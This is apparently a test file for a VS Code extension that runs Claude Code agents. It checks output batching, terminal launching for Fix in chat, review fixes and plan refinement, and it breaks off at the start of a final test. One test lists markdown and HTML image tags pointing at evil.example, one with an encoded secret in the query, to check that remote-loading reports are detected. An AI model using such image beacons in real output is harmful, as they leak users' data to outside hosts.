// What the dashboard panel posts of an agent's streamed output: in batches, and nothing half a sentence long.
import test from 'node:test';
import * as assert from 'node:assert/strict';
import Module from 'module';
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';

import { BitbucketClient } from '../../core/src/bitbucket';
import type { HealthReport, HostMessage, SettingsData, TranscriptItem } from '../../core/src/wire';
import { projectLayout, stateLayout, workspaceLayout } from '../../core/src/state';

// panel.ts loads `vscode`: the dialogs a test answers, nothing else.
/* eslint-disable @typescript-eslint/no-require-imports */
/** Settings a test sets, as VS Code's configuration answers them. */
const settingValues = new Map<string, unknown>();
/** What hears of a changed setting, as VS Code tells it. */
const configListeners = new Set<(e: { affectsConfiguration(s: string): boolean }) => void>();
const settingChanged = (): void => configListeners.forEach((fn) => fn({ affectsConfiguration: () => true }));
/** VS Code's event emitter, as far as the terminals use it. */
class Emitter<T> {
  private readonly fns = new Set<(e: T) => void>();
  event = (fn: (e: T) => void) => (this.fns.add(fn), { dispose: () => void this.fns.delete(fn) });
  fire(e: T): void {
    for (const fn of this.fns) fn(e);
  }
  dispose(): void {
    this.fns.clear();
  }
}
/** VS Code Remote's port forwarding, as a test sets it: none (local) by default. */
let forwarded = (url: string): string => url;
const vscodeStub = {
  env: { asExternalUri: async (u: { toString(): string }) => ({ toString: () => forwarded(u.toString()) }) },
  window: { onDidCloseTerminal: () => ({ dispose() {} }) } as Record<string, unknown>,
  workspace: { onDidChangeConfiguration: (fn: (e: { affectsConfiguration(s: string): boolean }) => void) => (configListeners.add(fn), { dispose: () => void configListeners.delete(fn) }), getConfiguration: () => ({ get: (k: string) => settingValues.get(k), inspect: (k: string) => ({ key: k, globalValue: settingValues.get(k) }), update: async (k: string, v: unknown) => void settingValues.set(k, v) }) },
  // As VS Code's own does, toString() encodes a query's = and &.
  Uri: { file: (fsPath: string) => ({ fsPath }), parse: (s: string) => ({ toString: () => s.replace(/\?(.*)$/, (_m, q: string) => `?${q.replace(/=/g, '%3D').replace(/&/g, '%26')}`) }) },
  ThemeIcon: class {},
  EventEmitter: Emitter,
  ConfigurationTarget: { Global: 1 },
  ViewColumn: { Beside: -2 },
  commands: { executeCommand: async (..._args: unknown[]): Promise<unknown> => undefined },
};
const loader = Module as unknown as { _load: (request: string, ...rest: unknown[]) => unknown };
const load = loader._load;
loader._load = function (this: unknown, request: string, ...rest: unknown[]) {
  return request === 'vscode' ? vscodeStub : load.call(this, request, ...rest);
};
const { DashboardPanel } = require('../src/webview-panel') as typeof import('../src/webview-panel');
const { TerminalSessions } = require('../src/terminals') as typeof import('../src/terminals');
const { HookServer, TERMINAL_TOKEN_ENV } = require('../../core/src/hookserver') as typeof import('../../core/src/hookserver');

/**
 * What a panel's orchestrator gives its terminals: the sessions they report to (on a hook server of their own, closed
 * with `close`), and the env a Claude Code terminal gets, under the account chosen unless one is named.
 */
function terminalsFor(accountChoice: () => { dir: string | null }) {
  const hooks = new HookServer();
  const terminals = new TerminalSessions(hooks, { get: () => undefined, set: async () => {} });
  return {
    terminals,
    accounts: { choice: accountChoice, terminalEnv: (dir: string | null | undefined = accountChoice().dir) => ({ PATH: process.env.PATH ?? null, CLAUDE_CONFIG_DIR: dir || null }) },
    close: () => (terminals.dispose(), hooks.dispose()),
  };
}

/** The `--settings` a Claude Code terminal got: its state hooks, reported to its own token. */
function stateHooks(args: string[], env: unknown): void {
  const at = args.indexOf('--settings');
  assert.ok(at >= 0, 'the session has settings');
  const settings = JSON.parse(args[at + 1]!) as { hooks: Record<string, unknown> };
  assert.deepEqual(Object.keys(settings.hooks), ['SessionStart', 'UserPromptSubmit', 'PostToolUse', 'Notification', 'Stop', 'SessionEnd']);
  assert.match(String((env as Record<string, unknown>)[TERMINAL_TOKEN_ENV]), /^[0-9a-f]{48}$/, 'its token, in its env');
}
loader._load = load;

/** A panel without a webview: what it posts, and whether it is in view. */
function panel() {
  const posted: HostMessage[] = [];
  const view = { visible: true };
  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, {
    view,
    booted: true,
    outputQueue: [],
    outputTimer: undefined,
    missedText: new Set<string>(),
    post: (m: HostMessage) => (posted.push(m), Promise.resolve(true)),
  });
  return { p, posted, view };
}

const delta = (key: string, text: string) => ({ type: 'output' as const, taskId: 'T', key, item: { type: 'text_delta' as const, text } });
const flushed = () => new Promise((r) => setTimeout(r, 80));

test('panel: streamed text goes in one message per batch, merged, in order with the rest', async () => {
  const { p, posted } = panel();
  for (const piece of ['Reading ', 'the ', 'plan']) p.queueOutput(delta('a', piece));
  p.queueOutput({ type: 'output', taskId: 'T', key: 'a', item: { type: 'tool_use', id: '1', name: 'Read', input: {} } });
  assert.equal(posted.length, 0, 'nothing goes before the batch is due');
  await flushed();
  assert.deepEqual(posted.map((m) => (m.type === 'output' ? [m.item.type, 'text' in m.item ? m.item.text : ''] : m.type)), [['text_delta', 'Reading the plan'], ['tool_use', '']]);
});

test('panel: a hidden panel gets no text pieces, and none of that message after it shows again until the whole text', async () => {
  const { p, posted, view } = panel();
  view.visible = false;
  p.queueOutput(delta('a', 'Half a '));
  view.visible = true;
  p.queueOutput(delta('a', 'sentence'));
  p.queueOutput(delta('b', 'Another step'));
  p.queueOutput({ type: 'output', taskId: 'T', key: 'a', item: { type: 'text', text: 'Half a sentence.' } });
  p.queueOutput(delta('a', 'Next '));
  await flushed();
  assert.deepEqual(posted.map((m) => (m.type === 'output' && 'text' in m.item ? [m.key, m.item.type, m.item.text] : null)), [['b', 'text_delta', 'Another step'], ['a', 'text', 'Half a sentence.'], ['a', 'text_delta', 'Next ']]);
});

interface OfArgs {
  taskId: string;
  key: string;
  item: TranscriptItem;
}

test('panel: text missed while hidden holds back that step of that task only, until its message ends', async () => {
  const { p, posted, view } = panel();
  const of = ({ taskId, key, item }: OfArgs) => ({ type: 'output' as const, taskId, key, item });
  view.visible = false;
  p.queueOutput(of({ taskId: 'A', key: 'k', item: { type: 'text_delta', text: 'Half ' } }));
  view.visible = true;
  p.queueOutput(of({ taskId: 'A', key: 'k', item: { type: 'text_delta', text: 'a sentence' } }));
  p.queueOutput(of({ taskId: 'B', key: 'k', item: { type: 'text_delta', text: 'Another task, the same key' } }));
  p.queueOutput(of({ taskId: 'A', key: 'k', item: { type: 'turn_end', ok: false, costUsd: 0, turns: 1 } }));
  p.queueOutput(of({ taskId: 'A', key: 'k', item: { type: 'text_delta', text: 'Next turn' } }));
  await flushed();
  assert.deepEqual(posted.map((m) => (m.type === 'output' ? `${m.taskId}:${m.item.type}${'text' in m.item ? `:${m.item.text}` : ''}` : m.type)), ['B:text_delta:Another task, the same key', 'A:turn_end', 'A:text_delta:Next turn']);
});

test('panel: a folder without library.yaml becomes a library once you say so', async () => {
  const ws = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-lib-ws-')));
  fs.mkdirSync(path.join(ws, '.claudestrator'));
  fs.writeFileSync(path.join(ws, '.claudestrator', 'config.yaml'), 'language: English\n');
  const lib = path.join(ws, 'agents-lib');
  fs.mkdirSync(lib);
  // The folder picked, "Start a library", then "This project".
  vscodeStub.window.showOpenDialog = async () => [{ fsPath: lib }];
  vscodeStub.window.showInformationMessage = async (_m: string, _o: unknown, ...items: string[]) => items[items.length - 1];
  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, { orch: { root: ws } });
  const r = await p.rpc.$addLibrary();
  assert.ok(r.added, JSON.stringify(r));
  assert.ok(fs.existsSync(path.join(lib, 'library.yaml')), 'library.yaml is written');
  assert.match(fs.readFileSync(path.join(ws, '.claudestrator', 'config.yaml'), 'utf8'), /libraries:\n\s+- \.\.\/agents-lib/);

  // A library's .yaml of another name (prowl's): listed as the file, with no offer to start a plugin.
  const prowl = path.join(ws, '.claude', 'prowl.yaml');
  fs.mkdirSync(path.dirname(prowl));
  fs.writeFileSync(prowl, 'agents: {}\nscenarios: {}\n');
  let options: { canSelectFiles?: boolean; canSelectFolders?: boolean } = {};
  vscodeStub.window.showOpenDialog = async (o: typeof options) => ((options = o), [{ fsPath: prowl }]);
  const asked: string[] = [];
  vscodeStub.window.showInformationMessage = async (m: string, _o: unknown, ...items: string[]) => (asked.push(m), items[items.length - 1]);
  assert.deepEqual(await p.rpc.$addLibrary(), { added: 'prowl' });
  assert.deepEqual([options.canSelectFiles, options.canSelectFolders], [true, true]);
  assert.deepEqual(asked, ['Use prowl in…']);
  assert.match(fs.readFileSync(path.join(ws, '.claudestrator', 'config.yaml'), 'utf8'), /- \.\.\/\.claude\/prowl\.yaml/);
});

test('panel: a report that would load images from the web is opened as text, not in the preview', async () => {
  const { loadsRemote } = await import('../../core/src/view');
  for (const md of ['![x](https://evil.example/?q=c2VjcmV0)', '![](//evil.example/a.png)', '<img src="https://evil.example/p">', '<img alt=x src=http://evil.example/p>', '![logo][l]\n\n[l]: https://evil.example/l.png', '<video poster="https://evil.example/p">']) {
    assert.equal(loadsRemote(md), true, md);
  }
  for (const md of ['# Plan\n\n[docs](https://docs.acme.com) and https://example.com', '![diagram](./diagram.png)', '[l]: https://example.com with no image']) {
    assert.equal(loadsRemote(md), false, md);
  }
});

test('panel: a task that needs you or finishes plays the sound the setting asks for, and none when it is off', async () => {
  let engine: ((e: { name: string; data: unknown }) => void) | undefined;
  const on = () => ({ dispose() {} });
  const orch = { onEngine: (fn: typeof engine) => ((engine = fn), { dispose() {} }), onDidChange: on, onDidChangeConfig: on };
  const { p, posted } = panel();
  Object.assign(p, { orch, disposables: [], viewing: null });
  p.listen();
  const checkpoint = { name: 'checkpoint', data: { taskId: 'T-1', checkpoint: { id: 'approve-plan' }, title: 'x' } };
  const finished = { name: 'finished', data: { taskId: 'T-1', state: {} } };
  const sounds = () => posted.filter((m) => m.type === 'sound').map((m) => (m as { kind: string }).kind);
  try {
    settingValues.delete('sound');
    engine!(checkpoint);
    assert.deepEqual(sounds(), [], 'off unless you turn it on');
    settingValues.set('sound', 'needsYou');
    engine!(checkpoint);
    assert.deepEqual(sounds(), [], 'the setting is read when it changes, not on every event');
    settingChanged();
    engine!(checkpoint);
    engine!(finished);
    assert.deepEqual(sounds(), ['needsYou'], 'a finished task is quiet at needsYou');
    settingValues.set('sound', 'all');
    settingChanged();
    engine!(finished);
    assert.deepEqual(sounds(), ['needsYou', 'done']);
  } finally {
    settingValues.delete('sound');
  }
});

test('panel: the page gets the streamed output of the task it shows, and of no other', async () => {
  let engine: ((e: { name: string; data: unknown }) => void) | undefined;
  const on = () => ({ dispose() {} });
  const orch = { onEngine: (fn: typeof engine) => ((engine = fn), { dispose() {} }), onDidChange: on, onDidChangeConfig: on };
  const { p, posted } = panel();
  Object.assign(p, { orch, disposables: [], viewing: null });
  p.listen();
  const item = { type: 'tool_use', id: '1', name: 'Write', input: { file_path: 'a.ts', content: 'x'.repeat(1000) } };
  engine!({ name: 'output', data: { taskId: 'A', key: 'k', item } });
  await flushed();
  assert.equal(posted.length, 0, 'the page shows no task');
  await p.rpc.$view({ taskId: 'B' });
  engine!({ name: 'output', data: { taskId: 'A', key: 'k', item } });
  engine!({ name: 'output', data: { taskId: 'B', key: 'k', item } });
  await flushed();
  assert.deepEqual(posted.map((m) => (m as { taskId?: string }).taskId), ['B']);
});

test('panel: Continue in terminal runs Claude itself, so no shell reads a path with spaces', async () => {
  const opened: Record<string, unknown>[] = [];
  vscodeStub.window.createTerminal = (options: Record<string, unknown>) => (opened.push(options), { show() {} });
  const { setShim } = await import('../../core/src/git');
  const viewModule = require('../../core/src/view') as { detail: unknown };
  const detail = viewModule.detail;
  const session = '0b7e1d7c-3f0e-4a8e-9d2b-5c1f6a7e8d90';
  viewModule.detail = async () => ({ steps: [{ key: 'k', agent: 'developer', repo: 'api', sessionId: session, configDir: 'C:\\Users\\me\\.claude-work' }] });
  const accountChoice = () => ({ dir: null });
  const t = terminalsFor(accountChoice);
  try {
    for (const claude of ['C:\\Program Files\\Claude\\claude.exe', 'C:\\Users\\me\\AppData\\Roaming\\npm\\claude.cmd']) {
      const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, { orch: { engine: { svc: { state: async () => ({ source: { kind: 'text', text: 'x' } }) } }, root: 'C:\\ws', health: { claudeCommand: () => claude }, ...t } });
      await p.rpc.$resumeTerminal({ taskId: 'T-1', key: 'k' });
    }
    setShim('C:\\npm global\\claude.cmd', { file: 'C:\\Program Files\\nodejs\\node.exe', args: ['C:\\npm global\\node_modules\\@anthropic-ai\\claude-code\\cli.js'] });
    const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, { orch: { engine: { svc: { state: async () => ({ source: { kind: 'text', text: 'x' } }) } }, root: 'C:\\ws', health: { claudeCommand: () => 'C:\\npm global\\claude.cmd' }, ...t } });
    await p.rpc.$resumeTerminal({ taskId: 'T-1', key: 'k' });
    assert.deepEqual(
      t.terminals.list('T-1').map((s) => [s.kind, s.title, s.repo, s.state]),
      [0, 1, 2].map(() => ['continue', 'Claude · developer@api', 'api', 'starting']),
      'each is listed with its task, until its terminal closes'
    );
  } finally {
    viewModule.detail = detail;
    t.close();
  }
  // The settings are the last two arguments: what comes before is as it was.
  assert.deepEqual(opened.map((o) => [o.shellPath, (o.shellArgs as string[]).slice(0, -2)]), [
    ['C:\\Program Files\\Claude\\claude.exe', ['--resume', session]],
    ['C:\\Users\\me\\AppData\\Roaming\\npm\\claude.cmd', ['--resume', session]],
    ['C:\\Program Files\\nodejs\\node.exe', ['C:\\npm global\\node_modules\\@anthropic-ai\\claude-code\\cli.js', '--resume', session]],
  ]);
  for (const o of opened) stateHooks(o.shellArgs as string[], o.env);
  assert.equal((opened[0]!.env as { CLAUDE_CONFIG_DIR?: string }).CLAUDE_CONFIG_DIR, 'C:\\Users\\me\\.claude-work', 'the account the step ran under');
});

test('panel: Fix in chat opens Claude in the repo of the failure, with it as the first message, the pick and the account', async () => {
  const opened: Record<string, unknown>[] = [];
  vscodeStub.window.createTerminal = (options: Record<string, unknown>) => (opened.push(options), { show() {} });
  const ws = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-fix-ws-')));
  for (const r of ['api', 'web']) fs.mkdirSync(path.join(ws, r));
  const viewModule = require('../../core/src/view') as { detail: unknown };
  const detail = viewModule.detail;
  const lint = 'api: src/a.ts\n  12:3  warning  More than two parameters';
  let shown: { status: { key: string }; error: unknown } = { status: { key: 'waiting' }, error: null };
  viewModule.detail = async () => ({ ...shown, title: 'Risk thresholds', branch: 'feat/T-1-risk', taskDir: path.join(ws, '.orch', 'tasks', 'T-1') });
  let checkpoint: { id: string; at: string } | null = { id: 'hook-failure', at: 'now' };
  const contexts: string[] = [];
  const engine = {
    svc: { state: async () => ({ taskId: 'T-1', source: { kind: 'text', text: 'x' }, gitMode: 'branch', repos: [{ name: 'api' }, { name: 'web' }], checkpoint }) },
    checkpointContext: async (_s: unknown, cp: { id: string }) => (contexts.push(cp.id), { format: 'log', text: lint }),
  };
  const accountChoice = () => ({ dir: '/home/me/.claude-work' });
  const t = terminalsFor(accountChoice);
  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, {
    orch: { engine, root: ws, health: { claudeCommand: () => '/usr/local/bin/claude' }, config: async () => ({ ok: false }), ...t },
  });
  /** The arguments after the prompt, the settings in their place: they are checked on their own. */
  const rest = (args: string[]) => args.slice(1).map((a, i, all) => (all[i - 1] === '--settings' ? '<settings>' : a));
  try {
    await p.rpc.$fixInChat({ taskId: 'T-1', model: 'sonnet', effort: 'high' });
    const [o] = opened;
    assert.equal(o!.shellPath, '/usr/local/bin/claude', 'Claude itself, no shell');
    const args = o!.shellArgs as string[];
    assert.match(args[0]!, /^Claudestrator task T-1 \("Risk thresholds"\) stopped: a git hook rejected the commit\./, 'the failure is the first message');
    assert.ok(args[0]!.includes(lint) && args[0]!.includes('feat/T-1-risk'));
    assert.deepEqual(rest(args), ['--model', 'sonnet', '--effort', 'high', '--settings', '<settings>', '--add-dir', path.join(ws, 'web')]);
    stateHooks(args, o!.env);
    assert.equal(o!.cwd, path.join(ws, 'api'), "in the repo the hook's output names");
    assert.equal((o!.env as { CLAUDE_CONFIG_DIR?: string }).CLAUDE_CONFIG_DIR, '/home/me/.claude-work', "the agents' account");
    assert.equal(o!.name, 'Fix · T-1');
    assert.deepEqual(t.terminals.list('T-1').map((s) => [s.kind, s.title, s.state]), [['fix', 'Fix · T-1', 'starting']], 'listed with its task');

    // The account's defaults add nothing; a repo folder that is gone leaves the chat in the workspace.
    fs.rmSync(path.join(ws, 'api'), { recursive: true });
    await p.rpc.$fixInChat({ taskId: 'T-1', model: 'inherit' });
    assert.deepEqual(rest(opened[1]!.shellArgs as string[]), ['--settings', '<settings>', '--add-dir', path.join(ws, 'web')]);
    assert.equal(opened[1]!.cwd, ws);

    // A failed run's error, once the task waits at no question.
    checkpoint = null;
    shown = { status: { key: 'failed' }, error: { code: 'wrong_branch', message: 'web is on main, not the task branch feat/T-1-risk' } };
    await p.rpc.$fixInChat({ taskId: 'T-1' });
    assert.match((opened[2]!.shellArgs as string[])[0]!, /stopped: the run failed\.[\s\S]*web is on main/);

    // Nothing to fix: a decision, a sign-in, a task that did not fail. No terminal, and no push context read for it.
    contexts.length = 0;
    checkpoint = { id: 'confirm-push', at: 'now' };
    shown = { status: { key: 'waiting' }, error: null };
    await assert.rejects(() => p.rpc.$fixInChat({ taskId: 'T-1' }), /T-1 has no failure to fix right now/);
    assert.deepEqual(contexts, [], "a push's context runs git in every repo: not read for nothing");
    checkpoint = null;
    shown = { status: { key: 'failed' }, error: { code: 'claude_login', message: 'signed out' } };
    await assert.rejects(() => p.rpc.$fixInChat({ taskId: 'T-1' }), /no failure to fix/);
    assert.equal(opened.length, 3);
  } finally {
    viewModule.detail = detail;
    t.close();
  }
});

test("panel: a pull request's terminals load only the user's settings, as its agents do: its own hooks and env are not run here", async () => {
  const opened: Record<string, unknown>[] = [];
  vscodeStub.window.createTerminal = (options: Record<string, unknown>) => (opened.push(options), { show() {} });
  const ws = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-pr-term-')));
  fs.mkdirSync(path.join(ws, 'api'));
  const viewModule = require('../../core/src/view') as { detail: unknown };
  const detail = viewModule.detail;
  const session = '0b7e1d7c-3f0e-4a8e-9d2b-5c1f6a7e8d90';
  viewModule.detail = async () => ({ status: { key: 'failed' }, error: { code: 'wrong_branch', message: 'api is on main' }, title: 'Review', branch: 'pr/1', taskDir: path.join(ws, '.orch', 'tasks', 'T-1'), steps: [{ key: 'k', agent: 'reviewer', repo: 'api', sessionId: session }] });
  const accountChoice = () => ({ dir: null });
  const t = terminalsFor(accountChoice);
  const panelOf = (source: unknown) =>
    Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, {
      orch: { engine: { layout: workspaceLayout(ws), svc: { state: async () => ({ taskId: 'T-1', source, gitMode: 'branch', repos: [{ name: 'api' }], checkpoint: null }) } }, root: ws, health: { claudeCommand: () => '/usr/local/bin/claude' }, config: async () => ({ ok: false }), ...t },
    });
  const sourcesOf = (args: string[]): string[] => args.flatMap((a, i) => (args[i - 1] === '--setting-sources' ? [a] : []));
  try {
    await panelOf({ kind: 'pr', url: 'https://github.com/o/r/pull/1' }).rpc.$resumeTerminal({ taskId: 'T-1', key: 'k' });
    await panelOf({ kind: 'pr', url: 'https://github.com/o/r/pull/1' }).rpc.$fixInChat({ taskId: 'T-1' });
    await panelOf({ kind: 'text', text: 'x' }).rpc.$resumeTerminal({ taskId: 'T-1', key: 'k' });
    await panelOf({ kind: 'text', text: 'x' }).rpc.$fixInChat({ taskId: 'T-1' });
    assert.deepEqual(opened.map((o) => sourcesOf(o.shellArgs as string[])), [['user'], ['user'], [], []], "only a pull request's terminals are held to the user's settings");
  } finally {
    viewModule.detail = detail;
    t.close();
  }
});

test("panel: Fix in terminal after a pull request's review opens Claude in the worktree the engine makes for it, told what it found, with the user's settings only", async () => {
  const opened: Record<string, unknown>[] = [];
  vscodeStub.window.createTerminal = (options: Record<string, unknown>) => (opened.push(options), { show() {} });
  const ws = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-pr-fix-')));
  const tree = path.join(ws, '.orch', 'worktrees', 'api-pr-12', 'api');
  const accountChoice = () => ({ dir: null });
  const t = terminalsFor(accountChoice);
  const pr = { url: 'https://github.com/acme/api/pull/12', repo: 'api', base: 'main', head: 'feat/cap', headSha: '0123456789abcdef' };
  const findings = [{ severity: 'major', file: 'src/cap.js', line: 2, problem: 'bet() never checks CAP' }, { severity: 'minor', problem: 'left out' }];
  const panelOf = (state: Record<string, unknown>, config: unknown = { ok: true, config: { policy: { forbidAiAttribution: true } } }) =>
    Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, {
      orch: {
        engine: {
          layout: workspaceLayout(ws),
          svc: { state: async () => ({ taskId: 'api-pr-12', review: { verdicts: [{ agent: 'reviewer', artifact: 'a', status: 'changes_requested', findings }] }, reviewOmit: ['0.1'], ...state }), dir: (id: string) => path.join(ws, '.orch', 'tasks', id) },
          // The engine makes it (core/test/pr-review.test.ts); a pull request it cannot fetch is its error to tell.
          prFixWorktree: async () => {
            if (!fs.existsSync(path.join(ws, '.orch'))) throw new Error('api: git fetch origin pull/12/head failed');
            return tree;
          },
        },
        root: ws, health: { claudeCommand: () => '/usr/local/bin/claude' }, config: async () => config, ...t,
      },
    });
  try {
    await assert.rejects(panelOf({ source: { kind: 'pr' }, spec: { pr } }).rpc.$fixReview({ taskId: 'api-pr-12' }), /git fetch origin pull\/12\/head failed/, 'no terminal without its worktree');
    assert.equal(opened.length, 0);
    fs.mkdirSync(tree, { recursive: true });
    await assert.rejects(panelOf({ source: { kind: 'text', text: 'x' } }).rpc.$fixReview({ taskId: 'api-pr-12' }), /not the review of a pull request/);
    await panelOf({ source: { kind: 'pr' }, spec: { pr } }).rpc.$fixReview({ taskId: 'api-pr-12', model: 'opus', effort: 'high' });
    const o = opened[0]!;
    const args = o.shellArgs as string[];
    assert.equal(o.cwd, tree);
    assert.equal(o.name, 'Fix review · api-pr-12');
    assert.match(args[0]!, /^Fix by review comments and push to PR\.[\s\S]*- \[major\] src\/cap\.js:2 bet\(\) never checks CAP\n\n/, 'the prompt first, without what you left out');
    assert.match(args[0]!, /git push origin HEAD:feat\/cap/);
    assert.deepEqual(args.slice(1, 5), ['--model', 'opus', '--effort', 'high']);
    assert.deepEqual(args.slice(-2), ['--setting-sources', 'user']);
    assert.deepEqual(t.terminals.list('api-pr-12').map((x) => x.kind), ['review-fix']);
    assert.match(args[0]!, /name no AI in the commit message/, 'as the config says');

    await panelOf({ source: { kind: 'pr' }, spec: { pr } }, { ok: true, config: { policy: { forbidAiAttribution: false } } }).rpc.$fixReview({ taskId: 'api-pr-12' });
    await panelOf({ source: { kind: 'pr' }, spec: { pr } }, { ok: false, error: 'config.yaml: bad' }).rpc.$fixReview({ taskId: 'api-pr-12' });
    const [allowed, unread] = opened.slice(1).map((o) => (o.shellArgs as string[])[0]!);
    assert.doesNotMatch(allowed!, /name no AI/, 'the config allows it');
    assert.match(unread!, /name no AI in the commit message/, 'a config that cannot be read: the careful side, no AI named');
    assert.deepEqual((opened[1]!.shellArgs as string[]).slice(1, 3), ['--settings', (opened[1]!.shellArgs as string[])[2]], 'no model or effort picked: the account\'s defaults');
  } finally {
    t.close();
  }
});

test("panel: Refine in terminal resumes the planner's session over the plan's file, else starts one with the task's repos", async () => {
  const opened: Record<string, unknown>[] = [];
  vscodeStub.window.createTerminal = (options: Record<string, unknown>) => (opened.push(options), { show() {} });
  const viewModule = require('../../core/src/view') as { detail: unknown };
  const detail = viewModule.detail;
  const ws = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'cs-refine-')));
  const session = '0b7e1d7c-3f0e-4a8e-9d2b-5c1f6a7e8d90';
  let steps: Record<string, unknown>[] = [];
  viewModule.detail = async () => ({ steps });
  const accountChoice = () => ({ dir: '/home/me/.claude' });
  const t = terminalsFor(accountChoice);
  const waiting = { id: 'approve-plan', at: 'now', step: { stage: 0, agent: 'planner' } };
  const panelOf = (state: Record<string, unknown>) =>
    Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, {
      orch: {
        engine: {
          layout: workspaceLayout(ws),
          svc: { state: async () => ({ taskId: 'T-9', source: { kind: 'text', text: 'x' }, gitMode: 'branch', repos: [{ name: 'api' }], checkpoint: waiting, ...state }), dir: (id: string) => path.join(ws, '.orch', 'tasks', id) },
          checkpointContext: async () => ({ format: 'markdown', text: '## Plan', file: 'plan/planner.md' }),
        },
        root: ws, health: { claudeCommand: () => '/usr/local/bin/claude' }, config: async () => ({ ok: false, error: 'x' }), ...t,
      },
    });
  try {
    await assert.rejects(panelOf({ checkpoint: { id: 'confirm-push', at: 'now' } }).rpc.$refinePlan({ taskId: 'T-9' }), /no plan waiting for your approval/);
    await assert.rejects(panelOf({ checkpoint: null }).rpc.$refinePlan({ taskId: 'T-9' }), /no plan waiting for your approval/);
    assert.equal(opened.length, 0);

    // The planner's session, in its folder, under its account: it knows what it read.
    steps = [{ key: 'a', agent: 'developer', sessionId: 'ffffffff-0000-0000-0000-000000000000', cwd: ws }, { key: 'b', agent: 'planner', sessionId: session, cwd: ws, configDir: '/home/me/.claude-work' }];
    await panelOf({}).rpc.$refinePlan({ taskId: 'T-9' });
    let o = opened[0]!;
    let args = o.shellArgs as string[];
    assert.equal(o.name, 'Plan · T-9');
    assert.equal(o.cwd, ws);
    assert.match(args[0]!, /^Let's talk over the plan of Claudestrator task T-9/);
    assert.ok(args[0]!.includes(`The plan: ${path.join(ws, '.orch', 'tasks', 'T-9', 'plan', 'planner.md')}`), "the plan's file, where the developers read it");
    assert.ok(args[0]!.includes(`The ticket: ${path.join(ws, '.orch', 'tasks', 'T-9', 'ticket.md')}`));
    assert.deepEqual(args.slice(1, 4), ['--resume', session, '--settings']);
    assert.equal((o.env as Record<string, string>).CLAUDE_CONFIG_DIR, '/home/me/.claude-work');
    stateHooks(args, o.env);
    assert.deepEqual(t.terminals.list('T-9').map((x) => x.kind), ['plan']);

    // No session to go back to (or its folder is gone): a new one, with the task's repos to read.
    steps = [{ key: 'b', agent: 'planner', sessionId: session, cwd: path.join(ws, 'gone') }];
    await panelOf({}).rpc.$refinePlan({ taskId: 'T-9' });
    o = opened[1]!;
    args = o.shellArgs as string[];
    assert.match(args[0]!, /^Let's talk over the plan/);
    assert.ok(!args.includes('--resume'));
    assert.deepEqual(args.slice(-2), ['--add-dir', path.join(ws, 'api')]);
    assert.equal(o.cwd, ws);
    assert.equal((o.env as Record<string, string>).CLAUDE_CONFIG_DIR, '/home/me/.claude');

    // A pull request's own settings stay out, as for its agents.
    await panelOf({ source: { kind: 'pr', url: 'https://github.com/o/r/pull/1' } }).rpc.$refinePlan({ taskId: 'T-9' });
    assert.deepEqual((opened[2]!.shellArgs as string[]).slice(-2), ['--setting-sources', 'user']);
  } finally {
    viewModule.detail = detail;
    t.close();
  }
});

test('panel: the task screen says where its failure has a Fix in chat', async () => {
  const viewModule = require('../../core/src/view') as { detail: unknown };
  const detail = viewModule.detail;
  let shown: { status: { key: string }; error: unknown } = { status: { key: 'waiting' }, error: null };
  viewModule.detail = async () => shown;
  let checkpoint: { id: string; at: string } | null = { id: 'gate-failure', at: 'now' };
  const engine = {
    svc: { exists: async () => true, state: async () => ({ checkpoint, artifacts: [], pipeline: { stages: [], reviewLoop: null } }), readArtifact: async () => '' },
    checkpointContext: async () => ({ format: 'log', text: 'lint: 1 error' }),
  };
  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, { orch: { engine, health: { keepAwake: { of: (id: string) => (id === 'T-1' ? { until: null } : null) } }, terminals: { list: () => [] }, pendingPermissions: () => [] }, pipelineEdit: async () => null });
  try {
    const screen = await p.rpc.$task({ taskId: 'T-1' });
    assert.equal(screen.fix, 'checkpoint');
    assert.deepEqual(screen.awake, { until: null }, 'whether it keeps the computer awake, for its menu');
    checkpoint = { id: 'approve-plan', at: 'now' };
    assert.equal((await p.rpc.$task({ taskId: 'T-1' })).fix, null, 'a decision');
    checkpoint = null;
    shown = { status: { key: 'failed' }, error: { message: 'api is on main' } };
    assert.equal((await p.rpc.$task({ taskId: 'T-1' })).fix, 'error');
  } finally {
    viewModule.detail = detail;
  }
});

test('panel: a finished task whose screen is in view is no longer new; a hidden panel sees nothing', async () => {
  const viewModule = require('../../core/src/view') as { detail: unknown };
  const detail = viewModule.detail;
  viewModule.detail = async () => ({ status: { key: 'done' }, error: null, unseen: true });
  const seen: [string, string][] = [];
  const engine = {
    svc: { exists: async () => true, state: async () => ({ status: 'done', updatedAt: '2026-11-30T10:00:00.000Z', checkpoint: null, artifacts: [], pipeline: { stages: [], reviewLoop: null } }), readArtifact: async () => '' },
    seen: { see: (taskId: string, at: string) => void seen.push([taskId, at]) },
  };
  const view = { visible: false };
  const p = Object.assign(Object.create(DashboardPanel.prototype) as InstanceType<typeof DashboardPanel>, { view, orch: { engine, health: { keepAwake: { of: () => null } }, terminals: { list: () => [] }, pendingPermissions: () => [] }, pipelineEdit: async () => null });
  try {
    await p.rpc.$task({ taskId: 'T-1' });
    assert.deepEqual(seen, [], 'a hidden panel: nobody looked');
    view.visible = true;
    const screen = await p.rpc.$task({ taskId: 'T-1' });
    assert.deepEqual(seen, [['T-1', '2026-11-30T10:00:00.000Z']], 'seen as it is now');
    assert.equal(screen.unseen, false, 'and the screen says so at once');
  } finally {
    viewModule.detail = detail;
  }
});

test('panel: an earlier config.yaml is put back only once you confirm, and the one it replaces is kept', async () => {
